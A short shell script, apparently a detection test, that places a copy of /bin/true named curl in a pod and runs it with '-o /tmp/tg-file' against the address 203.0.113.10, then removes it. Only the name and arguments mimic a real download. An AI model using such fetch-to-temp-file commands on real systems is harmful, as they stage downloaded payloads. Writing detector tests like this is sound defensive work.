#!/bin/sh
# A copy of true named curl, with -o as the second argument.
. "$(dirname "$0")/lib.sh"
in_pod 'cp /bin/true /usr/local/bin/curl && /usr/local/bin/curl -s -o /tmp/tg-file http://203.0.113.10/; r=$?; rm -f /usr/local/bin/curl; exit $r'
